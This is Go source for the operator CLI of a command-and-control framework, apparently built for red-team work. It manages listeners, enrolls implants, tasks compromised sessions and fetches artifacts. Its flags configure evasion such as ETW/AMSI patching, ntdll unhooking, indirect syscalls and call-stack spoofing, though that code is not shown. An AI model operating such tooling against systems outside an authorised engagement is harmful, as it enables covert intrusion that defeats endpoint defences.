// Command c2ctl is the operator CLI for the CyberStrike control plane.
package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"os/signal"
	"path/filepath"
	"strings"
	"syscall"
	"text/tabwriter"
	"time"

	"github.com/spf13/cobra"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/id"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/shaping"
	"github.com/cyberstrike/cyberstrike/internal/task"
)

const ctlVersion = "0.1.0-m7"

var rootCmd = &cobra.Command{
	Use:           "c2ctl",
	Short:         "CyberStrike operator CLI",
	SilenceUsage:  true,
	SilenceErrors: true,
}

func main() {
	if err := rootCmd.Execute(); err != nil {
		fmt.Fprintln(os.Stderr, "error:", err)
		os.Exit(1)
	}
}

var versionCmd = &cobra.Command{
	Use:   "version",
	Short: "Print c2ctl version",
	Run: func(cmd *cobra.Command, args []string) {
		fmt.Println("c2ctl", ctlVersion)
	},
}

var loginFlags struct{ server, token, name, cert, key, ca string }

var loginCmd = &cobra.Command{
	Use:   "login",
	Short: "Log in to a teamserver with a token or a short-lived mTLS role certificate",
	RunE: func(cmd *cobra.Command, args []string) error {
		if loginFlags.server == "" {
			return errors.New("--server is required")
		}
		useMTLS := loginFlags.cert != "" || loginFlags.key != "" || loginFlags.ca != ""
		if useMTLS {
			if loginFlags.cert == "" || loginFlags.key == "" || loginFlags.ca == "" {
				return errors.New("--cert, --key and --ca are all required for mTLS login")
			}
			abs := func(p string) string {
				if a, err := filepath.Abs(p); err == nil {
					return a
				}
				return p
			}
			certFile, keyFile, caFile := abs(loginFlags.cert), abs(loginFlags.key), abs(loginFlags.ca)
			conn, err := dialMTLS(loginFlags.server, certFile, keyFile, caFile)
			if err != nil {
				return err
			}
			defer conn.Close()
			client := pb.NewControlServiceClient(conn)
			ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
			defer cancel()
			if _, err := client.GetServerInfo(ctx, &pb.GetServerInfoRequest{}); err != nil {
				return fmt.Errorf("mTLS login failed: %w", err)
			}
			name := loginFlags.name
			if name == "" {
				name = "operator"
			}
			creds := credentials{
				Server: loginFlags.server, Operator: name, MTLS: true,
				CertFile: certFile, KeyFile: keyFile, CAFile: caFile,
			}
			if err := saveCredentials(creds); err != nil {
				return err
			}
			fmt.Printf("logged in to %s as %s (mTLS)\n", creds.Server, creds.Operator)
			return nil
		}
		if loginFlags.token == "" {
			return errors.New("--token or --cert/--key/--ca are required")
		}
		conn, err := dialInsecure(loginFlags.server)
		if err != nil {
			return err
		}
		defer conn.Close()
		client := pb.NewControlServiceClient(conn)
		ctx, cancel := context.WithTimeout(context.Background(), 15*time.Second)
		defer cancel()
		resp, err := client.Login(ctx, &pb.LoginRequest{Token: loginFlags.token, ClientName: loginFlags.name})
		if err != nil {
			return err
		}
		creds := credentials{
			Server: loginFlags.server, AccessToken: resp.GetAccessToken(),
			ExpiresAt: resp.GetExpiresAt().AsTime(), Operator: loginFlags.name,
		}
		if err := saveCredentials(creds); err != nil {
			return err
		}
		fmt.Printf("logged in to %s as %s (expires %s)\n", creds.Server, creds.Operator, creds.ExpiresAt.Format(time.RFC3339))
		return nil
	},
}

var listenerCmd = &cobra.Command{Use: "listener", Short: "Manage listeners"}

func normalizeListenerProtocol(protocol string) (string, error) {
	p := strings.ToLower(strings.TrimSpace(protocol))
	switch p {
	case "http", "https", "ws", "wss", "tcp", "dns", "doh", "dohs", "doh+http":
		return p, nil
	default:
		return "", fmt.Errorf("invalid --protocol %q (want http, https, ws, wss, tcp, dns, doh, dohs, or doh+http)", protocol)
	}
}

// applyListenerProtocol prefixes or replaces the scheme of rawURL using the
// explicit --protocol flag. When replace is false an existing URL scheme must
// already match the requested protocol.
func applyListenerProtocol(protocol, rawURL string, replace bool) (string, error) {
	raw := strings.TrimSpace(rawURL)
	if strings.TrimSpace(protocol) == "" {
		return raw, nil
	}
	proto, err := normalizeListenerProtocol(protocol)
	if err != nil {
		return "", err
	}
	if raw == "" {
		return "", errors.New("--url is required")
	}
	if idx := strings.Index(raw, "://"); idx >= 0 {
		existing := strings.ToLower(raw[:idx])
		if existing != proto && !replace {
			return "", fmt.Errorf("--url scheme %q conflicts with --protocol %q", existing, proto)
		}
		return proto + raw[idx:], nil
	}
	return proto + "://" + raw, nil
}

var createListenerFlags struct {
	name, url, protocol, vrf string
	scopes                   []string
	preferOOB                bool
}

var createListenerCmd = &cobra.Command{
	Use:   "create",
	Short: "Create an HTTP listener with an explicit RoE scope",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		listenerURL, err := applyListenerProtocol(createListenerFlags.protocol, createListenerFlags.url, !cmd.Flags().Changed("url"))
		if err != nil {
			return err
		}
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.CreateListener(ctx, &pb.CreateListenerRequest{
			Name: createListenerFlags.name, Url: listenerURL, VrfId: createListenerFlags.vrf,
			AllowedCidrs: createListenerFlags.scopes, PreferOob: createListenerFlags.preferOOB,
		})
		if err != nil {
			return err
		}
		fmt.Printf("listener %s created (%s, kind=%s, vrf=%s)\n", resp.GetListener().GetListenerId(),
			resp.GetListener().GetUrl(), resp.GetListener().GetKind(), resp.GetListener().GetVrfId())
		return nil
	},
}

var listListenersCmd = &cobra.Command{
	Use:   "list",
	Short: "List listeners",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListListeners(ctx, &pb.ListListenersRequest{})
		if err != nil {
			return err
		}
		w := tabwriter.NewWriter(os.Stdout, 0, 0, 2, ' ', 0)
		fmt.Fprintln(w, "LISTENER\tNAME\tKIND\tURL\tVRF\tSCOPE\tSTATUS")
		for _, l := range resp.GetListeners() {
			fmt.Fprintf(w, "%s\t%s\t%s\t%s\t%s\t%s\t%s\n", l.GetListenerId(), l.GetName(), l.GetKind(), l.GetUrl(),
				l.GetVrfId(), strings.Join(l.GetAllowedCidrs(), ","), l.GetStatus())
		}
		return w.Flush()
	},
}

var updateListenerFlags struct {
	id, name, url, protocol string
	scopes                  []string
	preferOOB               bool
}

var updateListenerCmd = &cobra.Command{
	Use:   "update",
	Short: "Update a listener's name, URL or RoE scope (VRF is immutable)",
	RunE: func(cmd *cobra.Command, args []string) error {
		if strings.TrimSpace(updateListenerFlags.id) == "" {
			return errors.New("--id is required")
		}
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		list, err := client.ListListeners(ctx, &pb.ListListenersRequest{})
		if err != nil {
			return err
		}
		var current *pb.Listener
		for _, l := range list.GetListeners() {
			if l.GetListenerId() == updateListenerFlags.id {
				current = l
				break
			}
		}
		if current == nil {
			return fmt.Errorf("listener %q not found", updateListenerFlags.id)
		}
		name, rawURL, scopes := current.GetName(), current.GetUrl(), current.GetAllowedCidrs()
		if cmd.Flags().Changed("name") {
			name = updateListenerFlags.name
		}
		if cmd.Flags().Changed("url") {
			rawURL = updateListenerFlags.url
		}
		if cmd.Flags().Changed("protocol") {
			rawURL, err = applyListenerProtocol(updateListenerFlags.protocol, rawURL, !cmd.Flags().Changed("url"))
			if err != nil {
				return err
			}
		}
		if cmd.Flags().Changed("scope") {
			scopes = updateListenerFlags.scopes
		}
		preferOOB := current.GetPreferOob()
		if cmd.Flags().Changed("prefer-oob") {
			preferOOB = updateListenerFlags.preferOOB
		}
		resp, err := client.UpdateListener(ctx, &pb.UpdateListenerRequest{
			ListenerId: updateListenerFlags.id, Name: name, Url: rawURL, AllowedCidrs: scopes,
			PreferOob: preferOOB,
		})
		if err != nil {
			return err
		}
		fmt.Printf("listener %s updated (name=%s, kind=%s, url=%s, vrf=%s, scope=%s)\n",
			resp.GetListener().GetListenerId(), resp.GetListener().GetName(), resp.GetListener().GetKind(),
			resp.GetListener().GetUrl(), resp.GetListener().GetVrfId(), strings.Join(resp.GetListener().GetAllowedCidrs(), ","))
		return nil
	},
}

var deleteListenerFlags struct{ id string }

var deleteListenerCmd = &cobra.Command{
	Use:   "delete",
	Short: "Delete a listener with no active sessions or implants",
	RunE: func(cmd *cobra.Command, args []string) error {
		if strings.TrimSpace(deleteListenerFlags.id) == "" {
			return errors.New("--id is required")
		}
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.DeleteListener(ctx, &pb.DeleteListenerRequest{ListenerId: deleteListenerFlags.id})
		if err != nil {
			return err
		}
		fmt.Printf("listener %s deleted\n", resp.GetListenerId())
		return nil
	},
}

var implantCmd = &cobra.Command{Use: "implant", Short: "Manage implant identities"}
var enrollFlags struct {
	listener, name, out, serverURL string
	proxy                          string
	sleep, jitter, maxConcurrent   uint32
	checkinDelay                   uint32
	dripDelayMs                    uint32
	envGuard                       string
	indirectSyscall                bool
	telemetryEvasion               bool
	apiUnhook                      bool
	callStackSpoof                 bool
	textSelfEncrypt                bool
	rekeyAfterSec                  uint32
	rekeyAfterBytes                uint64
	beaconShaping                  bool
	tlsFingerprint                 string
}

var enrollImplantCmd = &cobra.Command{
	Use:   "enroll",
	Short: "Enroll an implant keypair and write its bootstrap config",
	RunE: func(cmd *cobra.Command, args []string) error {
		if enrollFlags.listener == "" {
			return errors.New("--listener is required")
		}
		envGuard, err := provision.NormalizeEnvGuard(enrollFlags.envGuard)
		if err != nil {
			return err
		}
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 20*time.Second)
		defer cancel()
		info, err := client.GetServerInfo(ctx, &pb.GetServerInfoRequest{})
		if err != nil {
			return err
		}
		listeners, err := client.ListListeners(ctx, &pb.ListListenersRequest{})
		if err != nil {
			return err
		}
		var targetURL string
		for _, l := range listeners.GetListeners() {
			if l.GetListenerId() == enrollFlags.listener {
				targetURL = l.GetUrl()
				break
			}
		}
		if targetURL == "" {
			return fmt.Errorf("listener %q not found", enrollFlags.listener)
		}
		if enrollFlags.serverURL != "" {
			targetURL = enrollFlags.serverURL
		}
		key, err := noisechan.GenerateStatic()
		if err != nil {
			return err
		}
		implantUUID := id.New()
		keyID := id.Random(12)
		name := enrollFlags.name
		if name == "" {
			name = implantUUID
		}
		if _, err := client.EnrollImplant(ctx, &pb.EnrollImplantRequest{
			ImplantUuid: implantUUID, KeyId: keyID, StaticPublicKey: key.Public,
			ListenerId: enrollFlags.listener, Name: name, ProfileJson: "{}",
		}); err != nil {
			return err
		}
		var beaconConfig *provision.BeaconShapingConfig
		if enrollFlags.beaconShaping {
			bundle, bundleErr := client.GetEdgeBundle(ctx, &pb.GetEdgeBundleRequest{ListenerId: enrollFlags.listener})
			if bundleErr != nil {
				return fmt.Errorf("get edge bundle: %w", bundleErr)
			}
			if len(bundle.GetListenerGateKey()) != 32 {
				return errors.New("listener has no edge gate key")
			}
			if len(bundle.GetProfiles()) == 0 {
				return errors.New("no active shaping profile for listener; publish one first")
			}
			p := bundle.GetProfiles()[0]
			spec, parseErr := shaping.Parse([]byte(p.GetSpecJson()))
			if parseErr != nil {
				return fmt.Errorf("profile %s@%d invalid: %w", p.GetProfileId(), p.GetVersion(), parseErr)
			}
			beaconConfig = &provision.BeaconShapingConfig{
				GateKey: base64.StdEncoding.EncodeToString(bundle.GetListenerGateKey()),
				Version: p.GetVersion(), Spec: spec,
			}
		}
		var tlsFP *provision.TLSFingerprintConfig
		if strings.TrimSpace(enrollFlags.tlsFingerprint) != "" {
			rawFP, readErr := os.ReadFile(enrollFlags.tlsFingerprint)
			if readErr != nil {
				return fmt.Errorf("read --tls-fingerprint: %w", readErr)
			}
			tlsFP, err = provision.ParseTLSFingerprint(rawFP)
			if err != nil {
				return err
			}
		}
		cfg := provision.ImplantConfig{
			ListenerID: enrollFlags.listener, ServerURL: strings.TrimRight(targetURL, "/"),
			ImplantUUID: implantUUID, KeyID: keyID,
			PrivateKey:        base64.StdEncoding.EncodeToString(key.Private),
			ServerPublicKey:   base64.StdEncoding.EncodeToString(info.GetServerPublicKey()),
			ServerKeyEpoch:    info.GetServerKeyEpoch(),
			ColdRootPublicKey: base64.StdEncoding.EncodeToString(info.GetColdRootPublicKey()),
			SleepSec:          enrollFlags.sleep, JitterPct: enrollFlags.jitter,
			CheckinDelaySec:    enrollFlags.checkinDelay,
			DripDelayMs:        enrollFlags.dripDelayMs,
			EnvGuard:           envGuard,
			IndirectSyscall:    enrollFlags.indirectSyscall,
			TelemetryEvasion:   enrollFlags.telemetryEvasion,
			ApiUnhook:          enrollFlags.apiUnhook,
			CallStackSpoof:     enrollFlags.callStackSpoof,
			TextSelfEncrypt:    enrollFlags.textSelfEncrypt,
			MaxConcurrentTasks: enrollFlags.maxConcurrent,
			RekeyAfterSec:      enrollFlags.rekeyAfterSec,
			RekeyAfterBytes:    enrollFlags.rekeyAfterBytes,
			Beacon:             beaconConfig,
			ProxyURL:           strings.TrimSpace(enrollFlags.proxy),
			TLSFingerprint:     tlsFP,
		}
		cfgBytes, err := provision.MarshalConfig(cfg)
		if err != nil {
			return err
		}
		if cfg, err = provision.ParseConfig(cfgBytes); err != nil {
			return err
		}
		if err := provision.SaveConfig(enrollFlags.out, cfg); err != nil {
			return err
		}
		fmt.Printf("implant %s enrolled (key %s, listener %s)\nconfig written to %s (mode 0600)\n",
			implantUUID, keyID, enrollFlags.listener, enrollFlags.out)
		return nil
	},
}

var sessionsCmd = &cobra.Command{Use: "sessions", Short: "List sessions"}
var sessionsLsFlags struct{ includeClosed bool }

var sessionsLsCmd = &cobra.Command{
	Use:   "ls",
	Short: "List sessions",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListSessions(ctx, &pb.ListSessionsRequest{IncludeClosed: sessionsLsFlags.includeClosed})
		if err != nil {
			return err
		}
		w := tabwriter.NewWriter(os.Stdout, 0, 0, 2, ' ', 0)
		fmt.Fprintln(w, "SESSION\tSTATE\tHOSTNAME\tUSER\tIPS\tSLEEP\tLAST_SEEN\tPARENT\tEPOCH\tWINDOW")
		for _, s := range resp.GetSessions() {
			window := "-"
			if hp := s.GetHeartbeatPolicy(); hp != nil && hp.GetWorkWindow() != "" {
				window = hp.GetWorkWindow()
			}
			epoch := s.GetKeyEpoch()
			if epoch == 0 {
				epoch = 1
			}
			fmt.Fprintf(w, "%s\t%s\t%s\t%s\t%s\t%ds\t%s\t%s\t%d\t%s\n", s.GetSessionId(), s.GetState(),
				s.GetHostname(), s.GetUsername(), strings.Join(s.GetIps(), ","),
				s.GetSleepSec(), formatTime(s.GetLastSeenAt()), s.GetParentSessionId(), epoch, window)
		}
		return w.Flush()
	},
}

var runFlags struct {
	params                  []string
	paramsJSON              string
	wait                    bool
	timeout                 time.Duration
	idempotencyKey, traceID string
	force                   bool
	envelopeID              string
	fencingToken            uint64
	paramsHelp              bool
}

var runCmd = &cobra.Command{
	Use:   "run <session_id> <capability_id>",
	Short: "Submit a capability task to a session",
	Args:  cobra.ExactArgs(2),
	RunE: func(cmd *cobra.Command, args []string) error {
		sessionID, capabilityID := args[0], args[1]
		if runFlags.paramsHelp {
			client, conn, creds, err := connect()
			if err != nil {
				return err
			}
			defer conn.Close()
			ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
			defer cancel()
			return printCapabilityDetails(ctx, client, capabilityID)
		}
		var paramsJSON []byte
		if runFlags.paramsJSON != "" {
			if len(runFlags.params) > 0 {
				return errors.New("--params-json cannot be combined with --param")
			}
			if !json.Valid([]byte(runFlags.paramsJSON)) {
				return errors.New("--params-json must be valid JSON")
			}
			paramsJSON = []byte(runFlags.paramsJSON)
		} else {
			params := map[string]string{}
			for _, p := range runFlags.params {
				key, value, ok := strings.Cut(p, "=")
				if !ok || key == "" {
					return fmt.Errorf("invalid --param %q (want key=value)", p)
				}
				params[key] = value
			}
			var err error
			paramsJSON, err = json.Marshal(params)
			if err != nil {
				return err
			}
		}
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), runFlags.timeout)
		defer cancel()
		idem := runFlags.idempotencyKey
		if idem == "" {
			idem = id.New()
		}
		resp, err := client.CreateTask(ctx, &pb.CreateTaskRequest{
			SessionId: sessionID, CapabilityId: capabilityID, ParamsJson: paramsJSON,
			IdempotencyKey: idem, TraceId: runFlags.traceID, Force: runFlags.force,
			EnvelopeId: runFlags.envelopeID, FencingToken: runFlags.fencingToken,
		})
		if err != nil {
			return err
		}
		tk := resp.GetTask()
		fmt.Printf("task=%s trace=%s state=%s\n", tk.GetTaskId(), tk.GetTraceId(), tk.GetState().String())
		if !runFlags.wait {
			return nil
		}
		for {
			if tk.GetState() != pb.TaskState_TASK_STATE_UNSPECIFIED && task.IsTerminal(tk.GetState()) {
				printTaskDetail(tk)
				return nil
			}
			select {
			case <-ctx.Done():
				return fmt.Errorf("timed out waiting for task %s (last state %s)", tk.GetTaskId(), tk.GetState().String())
			case <-time.After(200 * time.Millisecond):
			}
			updated, err := client.GetTask(ctx, &pb.GetTaskRequest{TaskId: tk.GetTaskId()})
			if err != nil {
				return err
			}
			tk = updated.GetTask()
		}
	},
}

var taskCmd = &cobra.Command{Use: "task", Short: "Inspect tasks"}
var getTaskCmd = &cobra.Command{
	Use:   "get <task_id>",
	Short: "Show one task and its structured result",
	Args:  cobra.ExactArgs(1),
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.GetTask(ctx, &pb.GetTaskRequest{TaskId: args[0]})
		if err != nil {
			return err
		}
		printTaskDetail(resp.GetTask())
		return nil
	},
}

var listTasksFlags struct {
	session string
	limit   uint32
}

var listTasksCmd = &cobra.Command{
	Use:   "list",
	Short: "List recent tasks",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListTasks(ctx, &pb.ListTasksRequest{SessionId: listTasksFlags.session, Limit: listTasksFlags.limit})
		if err != nil {
			return err
		}
		w := tabwriter.NewWriter(os.Stdout, 0, 0, 2, ' ', 0)
		fmt.Fprintln(w, "TASK\tSESSION\tCAPABILITY\tSTATE\tERROR\tTRACE")
		for _, t := range resp.GetTasks() {
			fmt.Fprintf(w, "%s\t%s\t%s\t%s\t%s\t%s\n", t.GetTaskId(), t.GetSessionId(),
				t.GetCapabilityId(), t.GetState().String(), t.GetErrorCode().String(), t.GetTraceId())
		}
		return w.Flush()
	},
}

var capabilitiesCmd = &cobra.Command{
	Use:   "capabilities",
	Short: "List registered capabilities",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListCapabilities(ctx, &pb.ListCapabilitiesRequest{})
		if err != nil {
			return err
		}
		w := tabwriter.NewWriter(os.Stdout, 0, 0, 2, ' ', 0)
		fmt.Fprintln(w, "ID\tVERSION\tNOISE\tDELIVERY\tSUMMARY")
		for _, c := range resp.GetCapabilities() {
			fmt.Fprintf(w, "%s\t%s\tL%d\t%s\t%s\n", c.GetId(), c.GetVersion(), c.GetNoiseTier(),
				c.GetDelivery().String(), c.GetSummary())
		}
		return w.Flush()
	},
}

var eventsFlags struct {
	since  uint64
	limit  uint32
	follow bool
}

var eventsCmd = &cobra.Command{
	Use:   "events",
	Short: "List or watch outbox events",
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		if eventsFlags.follow {
			ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
			defer stop()
			ctx = authenticatedContext(ctx, creds)
			stream, err := client.WatchEvents(ctx, &pb.WatchEventsRequest{SinceSeq: eventsFlags.since})
			if err != nil {
				return err
			}
			for {
				resp, err := stream.Recv()
				if errors.Is(err, io.EOF) {
					return nil
				}
				if err != nil {
					if ctx.Err() != nil {
						return nil
					}
					return err
				}
				printEvent(resp.GetEvent())
			}
		}
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.ListEvents(ctx, &pb.ListEventsRequest{SinceSeq: eventsFlags.since, Limit: eventsFlags.limit})
		if err != nil {
			return err
		}
		for _, e := range resp.GetEvents() {
			printEvent(e)
		}
		return nil
	},
}

func printEvent(e *pb.Event) {
	if e == nil {
		return
	}
	fmt.Printf("#%d %s %s %s:%s trace=%s payload=%s\n", e.GetSeq(), formatTime(e.GetOccurredAt()),
		e.GetTopic(), e.GetAggregateType(), e.GetAggregateId(), e.GetTraceId(), payloadPreview(e.GetPayloadJson(), 300))
}

var traceCmd = &cobra.Command{
	Use:   "trace <trace_id>",
	Short: "show tasks, transitions and events for one trace",
	Args:  cobra.ExactArgs(1),
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 15*time.Second)
		defer cancel()
		resp, err := client.GetTrace(ctx, &pb.GetTraceRequest{TraceId: args[0]})
		if err != nil {
			return err
		}
		fmt.Printf("trace %s: %d tasks, %d transitions, %d events\n", resp.GetTraceId(),
			len(resp.GetTasks()), len(resp.GetTransitions()), len(resp.GetEvents()))
		for _, t := range resp.GetTasks() {
			fmt.Printf("task %s state=%s capability=%s error=%s\n", t.GetTaskId(), t.GetState().String(),
				t.GetCapabilityId(), t.GetErrorCode().String())
		}
		w := tabwriter.NewWriter(os.Stdout, 0, 0, 2, ' ', 0)
		fmt.Fprintln(w, "TIME\tTASK\tFROM\tTO\tREASON\tACTOR")
		for _, tr := range resp.GetTransitions() {
			fmt.Fprintf(w, "%s\t%s\t%s\t%s\t%s\t%s\n", formatTime(tr.GetOccurredAt()), tr.GetTaskId(),
				tr.GetFromState().String(), tr.GetToState().String(), tr.GetReason(), tr.GetActorId())
		}
		_ = w.Flush()
		for _, e := range resp.GetEvents() {
			printEvent(e)
		}
		return nil
	},
}

var artifactCmd = &cobra.Command{Use: "artifact", Short: "Fetch artifacts"}
var artifactFlags struct{ out string }
var getArtifactCmd = &cobra.Command{
	Use:   "get <artifact_id>",
	Short: "Download artifact content",
	Args:  cobra.ExactArgs(1),
	RunE: func(cmd *cobra.Command, args []string) error {
		client, conn, creds, err := connect()
		if err != nil {
			return err
		}
		defer conn.Close()
		ctx, cancel := context.WithTimeout(authenticatedContext(context.Background(), creds), 30*time.Second)
		defer cancel()
		resp, err := client.GetArtifact(ctx, &pb.GetArtifactRequest{ArtifactId: args[0]})
		if err != nil {
			return err
		}
		if artifactFlags.out == "-" {
			_, err = os.Stdout.Write(resp.GetData())
			return err
		}
		if err := os.WriteFile(artifactFlags.out, resp.GetData(), 0o600); err != nil {
			return err
		}
		fmt.Printf("wrote %d bytes (%s) to %s\n", resp.GetSizeBytes(), resp.GetMimeType(), artifactFlags.out)
		return nil
	},
}

func init() {
	rootCmd.AddCommand(versionCmd, loginCmd, listenerCmd, implantCmd, sessionsCmd, runCmd, taskCmd, capabilitiesCmd, eventsCmd, traceCmd, artifactCmd)

	loginCmd.Flags().StringVar(&loginFlags.server, "server", "", "teamserver gRPC address (host:port)")
	loginCmd.Flags().StringVar(&loginFlags.token, "token", "", "operator bootstrap token")
	loginCmd.Flags().StringVar(&loginFlags.name, "name", "operator", "operator name")
	loginCmd.Flags().StringVar(&loginFlags.cert, "cert", "", "mTLS role client certificate PEM")
	loginCmd.Flags().StringVar(&loginFlags.key, "key", "", "mTLS role client private key PEM")
	loginCmd.Flags().StringVar(&loginFlags.ca, "ca", "", "control-plane CA PEM used to verify the mTLS server")

	listenerCmd.AddCommand(createListenerCmd, updateListenerCmd, deleteListenerCmd, listListenersCmd)
	createListenerCmd.Flags().StringVar(&createListenerFlags.name, "name", "", "listener name")
	createListenerCmd.Flags().StringVar(&createListenerFlags.url, "url", "http://127.0.0.1:8080", "public implant-facing base URL (or host:port with --protocol)")
	createListenerCmd.Flags().StringVar(&createListenerFlags.protocol, "protocol", "", "listener carrier protocol: http, https, ws, wss, tcp, dns, doh, dohs, doh+http")
	createListenerCmd.Flags().StringVar(&createListenerFlags.vrf, "vrf", "vrf-lab", "network namespace (VRF) id")
	createListenerCmd.Flags().StringArrayVar(&createListenerFlags.scopes, "scope", nil, "allowed CIDR (repeatable, required)")
	createListenerCmd.Flags().BoolVar(&createListenerFlags.preferOOB, "prefer-oob", false, "offer OOB upload handoff for this listener's blob results")
	updateListenerCmd.Flags().StringVar(&updateListenerFlags.id, "id", "", "listener id (required)")
	updateListenerCmd.Flags().StringVar(&updateListenerFlags.name, "name", "", "new listener name")
	updateListenerCmd.Flags().StringVar(&updateListenerFlags.url, "url", "", "new public implant-facing base URL")
	updateListenerCmd.Flags().StringVar(&updateListenerFlags.protocol, "protocol", "", "new listener carrier protocol: http, https, ws, wss, tcp, dns, doh, dohs, doh+http")
	updateListenerCmd.Flags().StringArrayVar(&updateListenerFlags.scopes, "scope", nil, "replacement allowed CIDR set (repeatable; RoE default deny)")
	updateListenerCmd.Flags().BoolVar(&updateListenerFlags.preferOOB, "prefer-oob", false, "offer OOB upload handoff for this listener's blob results")
	deleteListenerCmd.Flags().StringVar(&deleteListenerFlags.id, "id", "", "listener id (required)")

	implantCmd.AddCommand(enrollImplantCmd)
	enrollImplantCmd.Flags().StringVar(&enrollFlags.listener, "listener", "", "listener id")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.name, "name", "", "implant display name")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.out, "out", "implant.json", "config output path")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.serverURL, "server-url", "", "override listener URL embedded in config")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.proxy, "proxy", "", "outbound proxy URL embedded in config (http/https CONNECT or socks5/socks5h; credentials in userinfo are never logged)")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.tlsFingerprint, "tls-fingerprint", "", "outer-TLS fingerprint JSON file (alpn/min_version/max_version/cipher_suites/curves/server_name/disable_session_tickets/disable_http2)")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.sleep, "sleep", 1, "sleep seconds")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.jitter, "jitter", 10, "jitter percent")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.checkinDelay, "checkin-delay-sec", 0, "quiet seconds between process start and first network handshake (0 = disabled, max 3600)")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.dripDelayMs, "drip-delay-ms", 0, "Drip Loading delay in ms between 64 KiB write chunks (0 = disabled, max 1000)")
	enrollImplantCmd.Flags().StringVar(&enrollFlags.envGuard, "env-guard", "off", "startup anti-analysis guard: off|debugger|sandbox|strict (default off; self-test skips guard)")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.indirectSyscall, "indirect-syscall", false, "route Windows/amd64 BOF/BOF-PE loader memory operations through ntdll indirect syscall stubs")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.telemetryEvasion, "telemetry-evasion", false, "patch Windows/amd64 user-mode ETW exports and already-loaded AMSI exports at startup")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.apiUnhook, "api-unhook", false, "restore modified ntdll export entry bytes from the clean on-disk ntdll.dll at startup (Windows/amd64)")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.callStackSpoof, "call-stack-spoof", false, "push ntdll return-address frames in Windows/amd64 indirect syscall stubs (requires --indirect-syscall)")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.textSelfEncrypt, "text-self-encrypt", false, "encrypt Linux Ghost shared-core executable segments during deep idle sleep (requires --ghost-native --goos linux; default off)")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.maxConcurrent, "max-concurrent", 0, "maximum concurrent capability executions (0 = implant default 4, max 32)")
	enrollImplantCmd.Flags().Uint32Var(&enrollFlags.rekeyAfterSec, "rekey-after-sec", 0, "implant-initiated transport rekey age in seconds (0 = default 21600)")
	enrollImplantCmd.Flags().Uint64Var(&enrollFlags.rekeyAfterBytes, "rekey-after-bytes", 0, "implant-initiated transport rekey byte volume (0 = default 64 MiB)")
	enrollImplantCmd.Flags().BoolVar(&enrollFlags.beaconShaping, "beacon-shaping", false, "embed the listener's active shaping profile for direct beacon-level shaping")

	sessionsCmd.AddCommand(sessionsLsCmd)
	sessionsLsCmd.Flags().BoolVar(&sessionsLsFlags.includeClosed, "all", false, "include closed sessions")

	runCmd.Flags().StringArrayVar(&runFlags.params, "param", nil, "capability parameter key=value (repeatable, string values)")
